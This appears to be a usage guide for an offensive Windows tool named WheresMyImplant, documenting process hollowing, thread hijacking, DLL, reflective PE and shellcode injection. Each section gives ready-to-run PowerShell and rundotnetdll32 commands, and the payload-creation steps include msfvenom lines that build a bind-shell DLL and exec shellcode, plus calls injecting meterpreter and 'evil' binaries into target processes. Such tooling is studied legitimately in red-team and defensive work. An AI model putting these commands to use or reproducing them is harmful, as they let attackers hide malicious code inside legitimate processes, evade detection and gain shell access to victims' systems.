__Note: Providing a zero length or blank string for the process ID will cause the method to inject into the current process__

## Process Hollowing
#### Overview<br>
This technique starts a suspended process, then overwrites the suspended process with a new PE and continues execution.<Br>
#### PowerShell<br>
`[WheresMyImplant.Injection]::HollowProcess("notepad.exe", "meterpreter.exe")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,HollowProcess notepad.exe,meterpreter.exe`<br>

## Thread Hijacking
#### Overview<br>
This technique suspends the main thread of a process, alters the thread context so that the next executed instruction on the cpu register to point to our shellcode, and resumes the thread. After shellcode has finished executing, the original execution context is restored and the process resumes as normal.<br>
#### PowerShell
`[WheresMyImplant.Injection]::HijackThread("495", $shellcode)`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,HijackThread 495,<shellcode>`

## Dll Injection
#### Overview<br>
This technique creates a new thread in a process that calls LoadLibrary from kernel32 injecting the DLL into the remote process. Note: This is not reflective DLL Injection - that is covered in InjectPE<br>
#### Payload Creation
`msfvenom -p windows/x64/shell_bind_tcp --format dll --arch x64 > /tmp/bind64.dll`<br>
#### PowerShell
`[WheresMyImplant.Injection]::LoadDll("495", "C:\evil.dll")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,LoadDll "495","C:\evil.dll"`

## PE Injection
#### Overview<br>
This technique reflectively loads a PE in a process by allocating space in the process, adjusting the PE instruction offsets, and starts execution of the PE in a new thread.
#### PowerShell
`[WheresMyImplant.Injection]::InjectPE("495", "C:\evil.exe", "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPE "495","C:\evil.dll"`

## PE Injection String
#### Overview<br>
This technique reflectively loads a PE in a process by allocating space in the process, adjusting the PE instruction offsets, and starts execution of the PE in a new thread. The implementation reads in the PE from a base64 encoded string containing the bytes.
#### PowerShell
`[WheresMyImplant.Injection]::InjectPEString("495", $base64PE, "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPEString "495","<peString>,"arg1, arg2"`

## PE Injection from WMIFS
#### Overview<br>
This technique reflectively loads a PE in a process by allocating space in the process, adjusting the PE instruction offsets, and starts execution of the PE in a new thread. The implementation reads in the PE from a base64 encoded string stored in WMI.
#### PowerShell
`[WheresMyImplant.Injection]::InjectPEStringWMIFS("495", "WMIClassName", "FileName", "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPEStringWMIFS "495","WMIClassName","FileName","arg1, arg2"`

## PE Injection from Remote WMIFS
#### Overview<br>
This technique reflectively loads a PE in a process by allocating space in the process, adjusting the PE instruction offsets, and starts execution of the PE in a new thread. The implementation reads in the PE from a base64 encoded string stored in a remote WMI instance.
#### PowerShell
`[WheresMyImplant.Injection]::InjectPEStringWMIFSWMIFSRemote("495", "WMIClassName", "Username, "Password", "Filename", "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPEStringWMIFSWMIFSRemote "495","WMIClassName","Username,"Password","Filename","arg1, arg2"`

## Shell Code Injection
#### Overview<br>
This technique allocates space in a process, writes the bytes, and creates a new thread on the allocated space, executing the shellcode. Note: The Shellcode is read as base64 encoded string.
#### Payload Creation
`msfvenom -p windows/x64/exec --format csharp CMD=calc.exe | base64`<br>
#### PowerShell
`[WheresMyImplant.Injection]:: InjectShellCode("", $shellcode)`<br>
`[WheresMyImplant.Injection]:: InjectShellCode("495", $shellcode)`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectShellCode "",<shellcode>`<br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectShellCode "495",<shellcode>`

## Shell Code Injection from WMIFS Storage
#### Overview<br>
This technique allocates space in a process, writes the bytes, and creates a new thread on the allocated space, executing the shellcode. he implementation reads in the shellcode from a base64 encoded string stored in WMI instance.
#### Payload Creation
`msfvenom -p windows/x64/exec --format csharp CMD=calc.exe | base64`<br>
#### PowerShell
`[WheresMyImplant.Injection]:: InjectShellCodeWMIFS("495", "WMIClassName", "ShellCodeName")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectShellCodeWMIFS "495","WMIClassName", "ShellCodeName"`